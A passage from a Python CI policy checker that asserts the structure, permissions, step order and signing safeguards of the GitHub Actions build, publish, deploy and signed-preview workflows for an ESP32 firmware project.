        and changes_env.get("GITHUB_REF") == "${{ github.ref }}"
        and changes_env.get("PR_BASE_SHA") == "${{ github.event.pull_request.base.sha }}"
        and changes_env.get("PR_HEAD_SHA") == "${{ github.event.pull_request.head.sha }}"
        and "${{" not in changes_run,
        "build.yml:prepare relevance step must pass GitHub contexts via env without ${{}} in run",
    )
    require(
        "check-change-scope.py" not in changes_run
        and './scripts/release-relevance.sh --changed-pr "$PR_BASE_SHA" "$PR_HEAD_SHA"' in changes_run
        and './scripts/release-relevance.sh --changed-dev "$SOURCE_SHA"' in changes_run,
        "build.yml:prepare must not short-circuit release-relevance.sh with check-change-scope.py",
    )
    dev_push = "github.event_name == 'push' && github.ref == 'refs/heads/main'"
    initial_watch = [
        step for step in host_model["prepare"]["steps"]
        if step.get("name") == "Stop superseded Dev preparation"
    ]
    require(initial_watch == [{
        "name": "Stop superseded Dev preparation", "if": "${{ " + dev_push + " }}",
        "run": "python3 scripts/run-current-dev.py true",
    }] and host_model["prepare"]["steps"][1] == initial_watch[0],
        "build.yml: Dev preparation must check main before version selection")
    watched_builds = {
        "build-target": "Build target",
        "build": "Build all targets and exercise reproducibility plus disposable-key release contracts",
        "independent-rebuild-target": "Independently rebuild the target",
    }
    watch_args = "-e GITHUB_EVENT_NAME -e GITHUB_REF -e GITHUB_REPOSITORY -e GITHUB_SHA"
    watch_prefix = "${{ " + dev_push + " && 'python3 ./scripts/run-current-dev.py' || '' }}"
    for job, label in watched_builds.items():
        watched_steps = [step for step in host_model[job]["steps"] if step.get("name") == label]
        require(
            len(watched_steps) == 1
            and watched_steps[0].get("env", {}).get("DEV_WATCH_ARGS") ==
            "${{ " + dev_push + " && '" + watch_args + "' || '' }}"
            and watched_steps[0].get("env", {}).get("DEV_WATCH_PREFIX") == watch_prefix
            and '${watch_args[@]+"${watch_args[@]}"}' in str(watched_steps[0].get("run", ""))
            and '${watch_prefix[@]+"${watch_prefix[@]}"}' in str(watched_steps[0].get("run", "")),
            f"build.yml:{job} must watch Dev builds using only GitHub event and source metadata",
        )
    require(" ".join(host_model["prepare"].get("if", "").split()) == PREVIEW_OR_NON_PR,
            "build.yml:prepare must run on PRs only for a same-repository signed preview")
    require(job_has_need(build["build-target"], "prepare"),
            "build.yml:build-target must need prepare")
    require(job_has_need(build["build"], "prepare"), "build.yml:build must need prepare")
    require(job_has_need(build["build"], "build-target"),
            "build.yml:build must need build-target")
    require(host_model["build"].get("needs") == ["prepare", "build-target"],
            "build.yml:build must join only prepare and the producer matrix")
    require(host_model["build"].get("if") == BUILD_JOIN_IF,
            "build.yml:build must skip ordinary PRs and surface failed producer jobs")
    gate_marker = "    steps:\n      - name: Require every needed job to succeed\n"
    gate_start = build["build"].find(gate_marker)
    require(gate_start != -1,
            "build.yml:build must check every need result before any other step")
    gate_body = build["build"][gate_start + len(gate_marker):]
    gate_end = re.search(r"^      - ", gate_body, re.MULTILINE)
    gate_step = gate_body[: gate_end.start()] if gate_end else gate_body
    require(re.search(r"^        (if|continue-on-error):", gate_step, re.MULTILINE) is None,
            "build.yml:build need-result check must be unconditional and fatal")
    for need, variable in (("prepare", "NEEDS_PREPARE"),
                           ("build-target", "NEEDS_BUILD_TARGET")):
        require(f"          {variable}: ${{{{ needs.{need}.result }}}}\n" in gate_step
                and f'"{need}=${variable}"' in gate_step,
                f"build.yml:build must fail unless {need} succeeded")
    # The check lives in that first step itself and its last command is the verdict: a later
    # `failed=0` or a body moved into another step would turn it into a no-op.
    require('            if [ "${pair#*=}" != success ]; then\n' in gate_step
            and gate_step.count("failed=0") == 1
            and gate_step.rstrip().endswith('[ "$failed" -eq 0 ]'),
            "build.yml:build must fail unless every need succeeded")
    # The rules above name the usual edits; the exact reviewed body also rejects the rest (a dropped
    # `failed=1`, an early `exit 0`, an extra command). A non-fatal job would hide the verdict.
    require(gate_step.rstrip("\n") == BUILD_NEEDS_GATE.rstrip("\n"),
            "build.yml:build need-result check must equal the reviewed gate exactly")
    # Both independent stages use prepare's exact source/version decision. Their evidence can
    # finish before the producer/host gate; only publish joins both successful authorities.
    require(job_has_need(build["independent-rebuild-target"], "prepare"),
            "build.yml:independent-rebuild-target must need prepare")
    require(job_has_need(build["independent-rebuild"], "prepare"),
            "build.yml:independent-rebuild must need prepare")
    require(job_has_need(build["independent-rebuild"], "independent-rebuild-target"),
            "build.yml:independent-rebuild must need independent-rebuild-target")
    require(host_model["publish"].get("needs") == PUBLICATION_NEEDS,
            "build.yml:publish must need both host gates and both build inventories")
    require(
        job_has_need(build["deploy"], "build") and job_has_need(build["deploy"], "publish"),
        "build.yml:deploy must need both build and successful immutable Release publication",
    )
    require(host_model["independent-rebuild"].get("needs") == ["prepare", "independent-rebuild-target"],
            "build.yml:independent-rebuild must join only prepare and all independent targets")
    for name in ("logic-test", "logic-harness"):
        require(all(not ({"if", "continue-on-error"} & set(step)) for step in host_model[name]["steps"]),
                f"build.yml:{name}: all publication host steps must run and propagate failure")
        require(host_model[name].get("defaults") == {
            "run": {"shell": "python3 scripts/run-current-dev.py bash -e {0}"},
        } and all("shell" not in step for step in host_model[name]["steps"]),
            f"build.yml:{name} must watch every Dev host command")
    full_steps = [step for step in host_model["logic-test"]["steps"] if step.get("name") == "Run host-side logic tests"]
    require(host_model["logic-test"].get("strategy") == {
        "fail-fast": "false",
        "matrix": {"shard": "${{ fromJSON(needs.prepare.outputs.mode == 'dev' "
                             "&& '[\"runtime-browser\",\"policy\"]' || '[\"full\"]') }}"},
    } and "continue-on-error" not in host_model["logic-test"],
        "build.yml:logic-test must require both Dev host shards and the full manual suite")
    require(host_model["logic-test"].get("name") ==
            "${{ matrix.shard == 'full' && 'logic-test' || format('logic-test ({0})', matrix.shard) }}",
            "build.yml:logic-test must preserve the manual host evidence name")
    require(full_steps == [{
        "name": "Run host-side logic tests", "env": {"HOST_SHARD": "${{ matrix.shard }}"},
        "run": './scripts/run-mock-tests.sh --require-all --shard "$HOST_SHARD"',
    }],
            "build.yml:logic-test must run the fail-closed host gate")
    require("./scripts/run-mock-tests.sh --require-all" in build["logic-test"],
            "build.yml:logic-test must run the fail-closed host gate")
    for label, command in (
        ("Validate runner-neutral agent configuration", "./tools/agent-config/selftest.sh"),
        ("Validate repository syntax, links and workflow policy", "./scripts/repo-lint.sh"),
        ("Test the PR-gate command matcher", "./scripts/test-pr-gates.sh"),
    ):
        matches = [(name, step) for name in ("logic-test", "logic-harness")
                   for step in host_model[name]["steps"] if step.get("run") == command]
        require(len(matches) == 1 and matches[0][0] == "logic-harness"
                and matches[0][1].get("name") == label,
                "build.yml: full repository/agent preflight must run once in logic-harness")
    require("./scripts/run-sanitizer-tests.sh --self-test" in build["logic-harness"] and
            "./scripts/run-sanitizer-tests.sh" in build["logic-harness"],
            "build.yml:logic-harness must prove and run ASan/UBSan/LSan")
    unique_contract_steps = [step for step in host_model["logic-harness"]["steps"]
                             if step.get("name") == "Test ESP-IDF build contracts"]
    require(len(unique_contract_steps) == 1 and unique_contract_steps[0].get("run", "").strip() ==
            './scripts/ci-build-all.sh --self-test\n'
            'python3 scripts/check-sdkconfig-defaults.py --self-test\n'
            'test "$(./scripts/idf-version.sh)" = v6.1.1',
            "build.yml:logic-harness must retain exactly the unique ESP-IDF contract checks")
    for name in ("select-release-version.sh", "report-firmware-size.py", "check-dev-pages.py",
                 "wait-pages-build.py", "generate-ota-changelog.py", "check-build-gate-contract.py"):
        require(f"scripts/{name} --self-test" not in contents["build.yml"],
                "build.yml: shared self-tests belong only to the mandatory full host build-contract gate")
    build_target_refs = re.findall(
        r"^\s+ref:\s*([^\n#]+?)\s*$", build["build-target"], re.MULTILINE
    )
    require(build_target_refs == ["${{ github.event.pull_request.head.sha || github.sha }}"],
            "build.yml:build-target must check out the exact PR head (or push SHA)")
    require(
        '"${{ github.event.pull_request.head.sha || github.sha }}"' in build["build-target"] and
        "./scripts/ci-build-verify.sh" in build["build-target"]
        and "actions/cache@" not in build["build-target"]
        and "cache-hash" not in build["build-target"]
        and "cache-scope" not in build["build-target"],
        "build.yml:build-target provenance must bind ci-build-verify to the exact PR head",
    )
    # Reproducibility is built by a parallel matrix leg off main and compared in `build`. The skip of
    # the in-job rebuild must be an ARGUMENT: the container action never forwarded the former
    # CI_SKIP_REPRO environment variable, so the rebuild ran regardless.
    require(
        "leg: ${{ fromJSON(github.ref == 'refs/heads/main' && '[\"primary\"]' "
        "|| '[\"primary\",\"reproduction\"]') }}" in build["build-target"]
        and "matrix.leg == 'primary'" in build["build-target"]
        and "matrix.leg == 'reproduction'" in build["build-target"]
        and "--emit _repro" in build["build-target"]
        and "./scripts/check-reproducible-build.sh" in build["build-target"]
        and "name: firmware-repro-${{ matrix.target }}" in build["build-target"]
        and "--skip-repro" in build["build-target"]
        and "CI_SKIP_REPRO" not in build["build-target"],
        "build.yml:build-target must build a parallel reproduction leg off main and skip the "
        "in-job rebuild by argument",
    )
    require(
        "pattern: firmware-repro-*" in build["build"]
        and "run: python3 scripts/check-reproducible-artifacts.py --artifact-root . "
        "--repro-dir _repro" in build["build"]
        and build["build"].count("github.ref != 'refs/heads/main'") == 2,
        "build.yml:build must compare the reproduction copies with the primary builds off main",
    )
    build_refs = re.findall(r"^\s+ref:\s*([^\n#]+?)\s*$", build["build"], re.MULTILINE)
    require(build_refs == ["${{ github.event.pull_request.head.sha || github.sha }}"],
            "build.yml:build must check out the exact PR head (or push SHA)")
    require(
        '"${{ github.event.pull_request.head.sha || github.sha }}"' in build["build"] and
        "./scripts/ci-build-verify.sh" in build["build"]
        and "actions/cache@" not in build["build"]
        and "cache-hash" not in build["build"]
        and "cache-scope" not in build["build"],
        "build.yml:build provenance must bind ci-build-verify to the exact PR head",
    )
    leg = build["independent-rebuild-target"]
    join = build["independent-rebuild"]
    for label, job in (("independent-rebuild-target", leg), ("independent-rebuild", join)):
        job_refs = re.findall(r"^\s+ref:\s*([^\n#]+?)\s*$", job, re.MULTILINE)
        job_condition = (
            "github.ref == 'refs/heads/main' "
            "&& (github.event_name == 'push' || github.event_name == 'workflow_dispatch') "
            "&& needs.prepare.outputs.mode != 'test'"
        )
        if label == "independent-rebuild":
            job_condition += " && needs.prepare.outputs.firmware == 'yes'"
        require(
            job_refs == ["${{ github.sha }}"]
            and "persist-credentials: false" in job
            and " ".join(host_model[label].get("if", "").split()) == job_condition
            and "environment:" not in job
            and "contents: write" not in job
            and "actions/cache@" not in job,
            f"build.yml:{label} must be exact-head, key/write/environment/cache-free",
        )
    require(
        "./scripts/ci-build-all.sh" in leg
        and '--target "${{ matrix.target }}"' in leg
        and '"${{ github.sha }}"' in leg
        and '"${{ needs.prepare.outputs.release-version }}"' in leg
        and "printf '%s\\n' \"$DISPLAY_VERSION\" > version.txt" in leg
        and "needs.prepare.outputs.mode != 'test'" in leg
        and "name: firmware-independent-target-${{ matrix.target }}" in leg,
        "build.yml:independent-rebuild-target must rebuild one target from the exact source and "
        "release version",
    )
    require(
        "printf '%s\\n' \"$DISPLAY_VERSION\" > version.txt" in join
        and "pattern: firmware-independent-target-*" in join
        and "python3 scripts/check-build-artifact-inventory.py" in join
        and "--write --artifact-root . --source-root ." in join
        and '--expected-source-sha "$SOURCE_SHA" --version "$DISPLAY_VERSION"' in join
        and "needs.prepare.outputs.mode != 'test'" in join
        and "needs.prepare.outputs.firmware == 'yes'" in join
        and join.count("DISPLAY_VERSION: ${{ needs.prepare.outputs.release-version }}") == 2
        and "needs.build." not in join
        and "name: firmware-independent-rebuild" in join,
        "build.yml:independent-rebuild must bind the independent legs to the exact source and "
        "prepared release version",
    )
    require("environment: firmware-signing" in build["publish"],
            "build.yml:publish must retain the signing environment")
    require(
        job_permissions(build["publish"], "build.yml:publish")
        == {"actions": "read", "contents": "write", "pages": "read"},
        "build.yml:publish permissions must be exact for artifacts, Release mutation and Pages authority",
    )
    require("id-token" not in build["publish"],
            "build.yml:publish must not retain an unused OIDC permission")
    require("github.ref == 'refs/heads/main'" in build["publish"] and
            "(github.event_name == 'push' || github.event_name == 'workflow_dispatch')" in build["publish"],
            "build.yml:publish must remain main-push-only")
    publish_refs = re.findall(r"^\s+ref:\s*([^\n#]+?)\s*$", build["publish"], re.MULTILINE)
    require(
        publish_refs == ["${{ github.sha }}"]
        and build["publish"].count("persist-credentials: false") == 1,
        "build.yml:publish checkout must be exact-SHA and must not persist credentials",
    )
    require(
        job_permissions(build["deploy"], "build.yml:deploy")
        == {"actions": "read", "contents": "write", "pages": "write"}
        and "environment:" not in build["deploy"]
        and "OTA_SIGNING_KEY" not in build["deploy"]
        and "id-token" not in build["deploy"],
        "build.yml:deploy must have exact branch-deployment scope without signer/OIDC authority",
    )
    require(
        "github.ref == 'refs/heads/main'" in build["deploy"]
        and "(github.event_name == 'push' || github.event_name == 'workflow_dispatch')" in build["deploy"],
        "build.yml:deploy must remain main-push-only",
    )
    deploy_refs = re.findall(r"^\s+ref:\s*([^\n#]+?)\s*$", build["deploy"], re.MULTILINE)
    require(
        deploy_refs == ["${{ github.sha }}"]
        and build["deploy"].count("persist-credentials: false") == 1,
        "build.yml:deploy checkout must be exact-SHA and must not persist credentials",
    )
    require(build["publish"].count("python3 scripts/check-release-assets.py") == 3,
            "build.yml:publish must validate mode metadata plus draft and published Release bytes")
    require(
        "Classify first publication or immutable reuse" in build["publish"]
        and "id: release-mode" in build["publish"]
        and 'mode=reuse' in build["publish"]
        and 'mode=create' in build["publish"]
        and "Reuse and stage exact immutable Release bytes" in build["publish"]
        and "gh release download" in build["publish"]
        and "python3 scripts/prepare-reused-release.py" in build["publish"]
        and "_reuse-release.json _release-reuse-download . ./_fw" in build["publish"]
        and "--expect-state published-immutable" in build["publish"]
        and "Create draft release" in build["publish"]
        and "id: create-release" in build["publish"]
        and "draft: true" in build["publish"]
        and "fail_on_unmatched_files: true" in build["publish"]
        and "Bind complete draft Release and publish exact candidate" in build["publish"]
        and "DRAFT_RELEASE_ID: ${{ steps.create-release.outputs.id }}" in build["publish"]
        and '[[ "$DRAFT_RELEASE_ID" =~ ^[1-9][0-9]*$ ]]' in build["publish"]
        and 'gh api "repos/$GITHUB_REPOSITORY/releases/$DRAFT_RELEASE_ID" > "$draft_json"'
        in build["publish"]
        and '[[ "$release_id" == "$DRAFT_RELEASE_ID" ]]' in build["publish"]
        and "--expect-state draft" in build["publish"]
        and 'gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"'
        in build["publish"]
        and "Refetch and accept immutable published Release" in build["publish"]
        and "--expect-state published-immutable" in build["publish"],
        "build.yml:publish must fail-closed between first publication and immutable reuse",
    )
    publication = build["publish"]
    publish_steps = workflow_model(root / ".github/workflows/build.yml", contents["build.yml"])["jobs"]["publish"]["steps"]
    validate_signing_image_prefetch(publish_steps)
    required_publication_markers = (
        "Classify first publication or immutable reuse",
        "Reuse and stage exact immutable Release bytes",
        "Provision OTA signing key",
        "Verify production signing authority for all staged apps",
        "Assemble local Pages candidate before any publication",
        "python3 scripts/check-release-pages-bytes.py",
        "Upload signed firmware artifacts",
        "Create draft release",
        'gh api "repos/$GITHUB_REPOSITORY/releases/$DRAFT_RELEASE_ID" > "$draft_json"',
        "--expect-state draft",
        'gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"',
        "Refetch and accept immutable published Release",
        "--expect-state published-immutable",
    )
    require(
        all(marker in publication for marker in required_publication_markers),
        "build.yml:publish required local 16/16 Pages/create/reuse Release stage is missing",
    )
    require(
        publication.index("Classify first publication or immutable reuse")
        < publication.index("Reuse and stage exact immutable Release bytes")
        < publication.index("Provision OTA signing key")
        < publication.index("Verify production signing authority for all staged apps"),
        "build.yml:publish create/reuse staging order drifted",
    )
    require(
        publication.index("Verify production signing authority for all staged apps")
        < publication.index("Assemble local Pages candidate before any publication")
        < publication.index("python3 scripts/check-release-pages-bytes.py")
        < publication.index("Upload signed firmware artifacts")
        < publication.index("Create draft release"),
        "build.yml:publish local 16/16 Pages must precede signed upload and draft creation",
    )
    require(
        publication.index("Create draft release")
        < publication.index(
            'gh api "repos/$GITHUB_REPOSITORY/releases/$DRAFT_RELEASE_ID" > "$draft_json"'
        )
        < publication.index("--expect-state draft")
        < publication.index('gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"')
        < publication.index("Refetch and accept immutable published Release")
        < publication.rindex("--expect-state published-immutable"),
        "build.yml:publish draft bind/publish/immutable acceptance order drifted",
    )
    require(
        "publish-pages-branch.sh" not in publication
        and "check-published-release.py" not in publication
        and "secrets.GITHUB_TOKEN" not in publication,
        "build.yml:publish must stop after immutable Release acceptance and never mutate Pages",
    )
    require(
        build["publish"].count("if: steps.release-mode.outputs.mode == 'create'") == 7
        and build["publish"].count("if: steps.release-mode.outputs.mode == 'create' || steps.release-mode.outputs.mode == 'dev'") == 2
        and build["publish"].count("if: steps.release-mode.outputs.mode == 'reuse'") == 1
        and "if: always() && (steps.release-mode.outputs.mode == 'create' || steps.release-mode.outputs.mode == 'dev')" in build["publish"]
        and "Release appeared after create-mode classification; refusing key provisioning"
        in build["publish"],
        "build.yml:publish key/sign/Release mutation must be create-only and reuse must remain key-free",
    )
    require(
        "check-build-artifact-inventory.py" in build["publish"]
        and "--compare-to _ci-independent" in build["publish"]
        and build["publish"].index("check-build-artifact-inventory.py")
        < build["publish"].index("Provision OTA signing key")
        and '"$DISPLAY_VERSION" _unsigned "$SOURCE_SHA" . _ci-independent'
        in build["publish"],
        "build.yml:publish must compare independent bytes before signer private staging",
    )
    candidate_check = (
        './scripts/select-release-version.sh --require-release-candidate '
        '"$SOURCE_SHA" "$DISPLAY_VERSION"'
    )
    signed_upload_revalidation = (
        "Revalidate current Release candidate immediately before signed artifact upload"
    )
    signed_upload = "- name: Upload signed firmware artifacts"
    production_key_gate = "Verify production signing authority for all staged apps"
    require(
        build["publish"].count(candidate_check) == 8
        and build["publish"].count("--expected-public-key-digest") == 3
        and build["publish"].count("scripts/ota-signing-public-key.sha256") == 3
        and production_key_gate in build["publish"]
        and signed_upload_revalidation in build["publish"]
        and build["publish"].index("Reuse and stage exact immutable Release bytes")
        < build["publish"].index(production_key_gate)
        and build["publish"].index("Sign and stage release artifacts")
        < build["publish"].index(production_key_gate)
        < build["publish"].index(signed_upload_revalidation)
        < build["publish"].index(signed_upload),
        "build.yml:publish must pin all four production signatures and revalidate identity before signed artifact upload",
    )
    require(
        candidate_check
        + '\n          python3 scripts/check-signed-root-inventory.py . --version "$DISPLAY_VERSION"'
        + "\n\n      - name: Upload signed firmware artifacts"
        in build["publish"],
        "build.yml:publish signed artifact upload must be adjacent to candidate and root-inventory revalidation",
    )
    patch_command = 'gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"'
    require(
        candidate_check + "\n          " + patch_command in build["publish"],
        "build.yml:publish must refresh current main/tag authority immediately before draft publication",
    )
    require(
        "python3 scripts/prepare-reused-release.py" in build["publish"]
        and "--version \"$DISPLAY_VERSION\" --source-sha \"$SOURCE_SHA\"" in build["publish"]
        and "RELEASE_MODE: ${{ steps.release-mode.outputs.mode }}" in build["publish"]
        and 'release_dir=_release-reuse-download' in build["publish"]
        and './_site "$release_dir" --version "$DISPLAY_VERSION"' in build["publish"],
        "build.yml:publish must build and bind Pages from exact reused immutable Release bytes",
    )
    root_pages_check = "python3 scripts/check-release-pages-bytes.py"
    require(
        root_pages_check in build["publish"]
        and build["publish"].index(root_pages_check)
        < build["publish"].index(signed_upload_revalidation)
        < build["publish"].index(signed_upload)
        < build["publish"].index("Create draft release"),
        "build.yml:publish must bind all local 16/16 Pages parts before any upload, "
        "or Release publication",
    )
    pages_source_check = "python3 scripts/check-pages-source.py"
    require(
        build["publish"].count(pages_source_check) == 1,
        "build.yml:publish must validate branch-backed Pages once before entering the signing boundary",
    )
    main_root_paths = Counter(
        {
            template.format(version="${{ needs.build.outputs.display-version }}"): 2
            for template in SIGNED_ROOT_TEMPLATES
        }
    )
    require(
        signed_root_upload_paths(build["publish"]) == main_root_paths
        and build["publish"].count("python3 scripts/check-signed-root-inventory.py .") == 2
        and "tesla-key-esp32*.bin" not in build["publish"],
        "build.yml:publish must gate and explicitly list the exact 12 root BINs before both uploads",
    )
    exact_main_artifact_name = (
        "name: tesla-key-esp32-${{ needs.build.outputs.display-version }}-${{ github.sha }}"
    )
    require(
        exact_main_artifact_name in build["publish"]
        and exact_main_artifact_name in build["deploy"],
        "build.yml publish/deploy must share one exact SHA/version-bound artifact identity",
    )
    require(
        signed_stage_upload_paths(build["publish"])
        == Counter({path: 1 for path in SIGNED_STAGE_PATHS}),
        "build.yml:publish must explicitly upload the exact 16 signer-owned layout inputs",
    )
    forbidden_pages_actions = (
        "actions/configure-pages@",
        "actions/upload-pages-artifact@",
        "actions/deploy-pages@",
    )
    require(
        not any(action in text for text in contents.values() for action in forbidden_pages_actions),
        "workflows must not mix Actions Pages deployment with gh-pages branch authority",
    )
    deploy = build["deploy"]
    deploy_download = "Download exact signed Release and Pages candidate"
    deploy_inventory = "python3 scripts/check-signed-root-inventory.py ./_deploy-input"
    deploy_manifest = "python3 scripts/check-pages-manifest.py ./_deploy-input/_site"
    deploy_bytes = "python3 scripts/check-release-pages-bytes.py"
    deploy_authority = "Revalidate branch-backed Pages authority immediately before deployment"
    deploy_push = "- name: Deploy root site to gh-pages"
    deploy_accept = "Accept branch-served Pages against immutable Release bytes"
    require(
        "name: tesla-key-esp32-${{ needs.build.outputs.display-version }}-${{ github.sha }}"
        in deploy
        and "path: _deploy-input" in deploy
        and deploy.count(pages_source_check) == 4
        and "./scripts/select-release-version.sh --require-published-release" in deploy
        and 'python3 scripts/check-release-assets.py "$release_json" ./_deploy-input'
        in deploy
        and "--expect-state published-immutable" in deploy
        and "--expected-public-key-digest scripts/ota-signing-public-key.sha256" in deploy,
        "build.yml:deploy must download the exact SHA/version artifact and revalidate Pages plus immutable Release authority",
    )
    require(
        deploy.index(deploy_download)
        < deploy.index(deploy_inventory)
        < deploy.index(deploy_manifest)
        < deploy.index(deploy_bytes)
        < deploy.index(deploy_authority)
        < deploy.index("./scripts/select-release-version.sh --require-published-release")
        < deploy.index('python3 scripts/check-release-assets.py "$release_json" ./_deploy-input')
        < deploy.index(deploy_push)
        < deploy.index(deploy_accept),
        "build.yml:deploy artifact validation/authority/branch push/live acceptance order drifted",
    )
    require(
        "            --expected-public-key-digest scripts/ota-signing-public-key.sha256\n\n"
        "      - name: Deploy root site to gh-pages"
        in deploy,
        "build.yml:deploy branch mutation must be adjacent to full immutable Release byte revalidation",
    )
    final_release_api = (
        'gh api "repos/$GITHUB_REPOSITORY/releases/tags/v$RELEASE_VERSION" > "$release_json"'
    )
    final_release_check = "python3 scripts/check-published-release.py"
    final_release_arg = '--release-json "$release_json"'
    require(
        final_release_api in deploy
        and final_release_check in deploy
        and final_release_arg in deploy
        and deploy.index(deploy_push) < deploy.rindex(final_release_api)
        < deploy.index(final_release_check),
        "build.yml:deploy must fetch fresh immutable Release metadata after branch publication",
    )
    require(
        "Deploy dev site to gh-pages" in deploy
        and "./scripts/publish-pages-branch.sh dev ./_deploy-input/_site" in deploy
        and "if: needs.build.outputs.mode == 'dev'" in deploy
        and "python3 scripts/check-dev-pages.py" in deploy,
        "build.yml:deploy must include dev branch publication",
    )
    dev_pages_name = "Revalidate branch-backed Pages authority immediately before dev deployment"
    deploy_steps = workflow_model(root / ".github/workflows/build.yml", contents["build.yml"])["jobs"]["deploy"]["steps"]
    validate_deploy_signed_candidate(deploy_steps)
    dev_pages_steps = [(index, step) for index, step in enumerate(deploy_steps) if step.get("name") == dev_pages_name]
    expected_dev_pages = {
        "name": dev_pages_name,
        "if": "needs.build.outputs.mode == 'dev'",
        "env": {"GH_TOKEN": "${{ github.token }}"},
        "run": "set -euo pipefail\n"
               'pages_json="$(mktemp)"\n'
               "trap 'rm -f \"$pages_json\"' EXIT\n"
               'gh api "repos/$GITHUB_REPOSITORY/pages" > "$pages_json"\n'
               'python3 scripts/check-pages-source.py "$pages_json"\n',
    }
    require(len(dev_pages_steps) == 1 and dev_pages_steps[0][1] == expected_dev_pages,
            "build.yml:deploy must fail closed on fresh branch-backed Pages authority before Dev write")
    dev_pages_index = dev_pages_steps[0][0]
    require(dev_pages_index + 1 < len(deploy_steps) and
            deploy_steps[dev_pages_index + 1].get("name") == "Deploy dev site to gh-pages",
            "build.yml:deploy Dev Pages authority check must immediately precede branch publication")
    dev_revalidation = "- name: Revalidate current main immediately before dev deployment"
    dev_publish = deploy[deploy.index("- name: Deploy dev site to gh-pages"):
                         deploy.index("- name: Accept branch-served Pages against dev build artifacts")]
    require("SOURCE_SHA: ${{ github.sha }}" in dev_publish,
            "build.yml:deploy must bind every dev publisher retry to the exact workflow source SHA")
    require(
        dev_revalidation in deploy
        and deploy.index(dev_revalidation) < deploy.index("- name: Deploy dev site to gh-pages")
        and "./scripts/select-release-version.sh --require-current-main \"$SOURCE_SHA\""
        in deploy[deploy.index(dev_revalidation):deploy.index("- name: Deploy dev site to gh-pages")],
        "build.yml:deploy must refetch current main immediately before the in-place dev channel write "
        "(a re-run of a superseded deploy job must not overwrite a newer dev channel)",
    )
    require("contents: write" not in build["prepare"]
            and "contents: write" not in build["logic-test"]
            and "contents: write" not in build["logic-harness"]
            and "contents: write" not in build["build"],
            "build.yml: untrusted build jobs must not write repository contents")
    require(
        build["logic-test"].count("fetch-depth: 0") == 1,
        "build.yml:logic-test must retain full history for host verification",
    )

    for label, job in host_model.items():
        checkouts = [step for step in job.get("steps", [])
                     if str(step.get("uses", "")).startswith("actions/checkout@")]
        if label in ("publish", "deploy"):
            require(len(checkouts) == 1 and checkouts[0].get("with") == {
                "ref": "${{ github.sha }}", "fetch-depth": "0", "filter": "blob:none",
                "persist-credentials": "false"},
                "build.yml: publication checkout must retain exact source/full history and filter only blobs")
        else:
            require(all("filter" not in step.get("with", {}) for step in checkouts),
                    "build.yml: compiler and host checkouts must retain self-contained historical blobs")

    signed_text = contents.get("signed-pr-preview.yml", "")
    signed = jobs_by_file.get("signed-pr-preview.yml")
    require(
        re.search(r"^  workflow_run:\s*$", signed_text, re.MULTILINE) is not None
        and "workflows: [build]" in signed_text
        and "types: [completed]" in signed_text,
        "signed-pr-preview.yml must remain a default-branch-owned completed-build workflow_run",
    )
    require(signed is not None and {"validate", "trusted-rebuild", "sign-preview"} <= set(signed),
            "signed-pr-preview.yml jobs are incomplete")
    require(job_has_need(signed["trusted-rebuild"], "validate"),
            "signed-pr-preview.yml:trusted-rebuild must need validate")
    require(job_has_need(signed["sign-preview"], "validate") and
            job_has_need(signed["sign-preview"], "trusted-rebuild") and job_has_need(signed["sign-preview"], "trusted-host"),
            "signed-pr-preview.yml:sign-preview must need validation and trusted rebuild")
    preview_model = workflow_model(root / ".github/workflows/signed-pr-preview.yml", signed_text)["jobs"]
    acceptance = preview_model["trusted-host"]
    require(acceptance.get("needs") == "validate"
            and acceptance.get("if") == "needs.validate.outputs.eligible == 'true'"
            and acceptance.get("strategy") == {"fail-fast": "false", "matrix": {"suite": ["logic", "protocol"]}}
            and "continue-on-error" not in acceptance,
            "signed-pr-preview.yml full host acceptance must cover both suites before signing")
    host_steps = acceptance["steps"]
    require(host_steps[0].get("with") == {"ref": "${{ needs.validate.outputs.head-sha }}",
                "fetch-depth": "0", "persist-credentials": "false"},
            "signed-pr-preview.yml full host checkout must be producer-path-compatible and exact-head")
    require(len(host_steps) == 3 and host_steps[1].get("if") == "matrix.suite == 'logic'"
            and host_steps[2].get("if") == "matrix.suite == 'protocol'"
            and all("continue-on-error" not in step for step in host_steps)
            and "./tools/agent-config/selftest.sh" in host_steps[1].get("run", "")
            and "./scripts/run-mock-tests.sh --require-all" in host_steps[1].get("run", "")
            and "--profile" not in host_steps[1].get("run", "")
            and "./scripts/repo-lint.sh" in host_steps[1].get("run", "")
            and "./scripts/verify-vendored-stub.sh --source\n" in host_steps[1].get("run", "")
            and "./scripts/test-tesla-ble-harness.sh --require-all" in host_steps[2].get("run", "")
            and "./scripts/run-sanitizer-tests.sh --self-test" in host_steps[2].get("run", "")
            and "./scripts/run-sanitizer-tests.sh\n" in host_steps[2].get("run", "")
            and "./scripts/test-pr-gates.sh" in host_steps[2].get("run", ""),
            "signed-pr-preview.yml full host acceptance commands must not be reduced")
    for name in ("select-release-version.sh", "report-firmware-size.py", "check-dev-pages.py",
                 "wait-pages-build.py", "generate-ota-changelog.py", "check-build-gate-contract.py"):
        require(f"scripts/{name} --self-test" not in signed_text,
                "signed-pr-preview.yml: shared self-tests belong only to run-mock-tests.sh --require-all")
    expected_needs = {
        "preview-version": ["validate"],
        "trusted-rebuild-target": ["validate", "preview-version"],
        "trusted-rebuild": ["validate", "preview-version", "trusted-rebuild-target"],
    }
    for name, needs in expected_needs.items():
        job, model = signed[name], preview_model[name]
        actual_needs = model.get("needs")
        if isinstance(actual_needs, str): actual_needs = [actual_needs]
        require(actual_needs == needs and model.get("if") == "needs.validate.outputs.eligible == 'true'"
                and "continue-on-error" not in model
                and all(not ({"if", "continue-on-error"} & set(step)) for step in model["steps"])
                and "actions/cache@" not in job and "firmware-unsigned" not in job
                and "working-directory:" not in job and "persist-credentials: false" in job,
                f"signed-pr-preview.yml:{name} must be default-owned, exact-head, producer-path-compatible and primary-isolated")
    version = signed["preview-version"]
    require("ref: ${{ github.sha }}" in version
            and "./scripts/select-release-version.sh --latest-published-stable" in version
            and "version: ${{ steps.trusted-version.outputs.version }}" in version,
            "signed-pr-preview.yml trusted preview version must be captured before PR code")
    leg = signed["trusted-rebuild-target"]
    require(preview_model["trusted-rebuild-target"].get("strategy") == {
                "fail-fast": "false", "matrix": {"target": ["esp32", "esp32s3", "esp32c3", "esp32c6"]}},
            "signed-pr-preview.yml: exact four-target matrix drift")
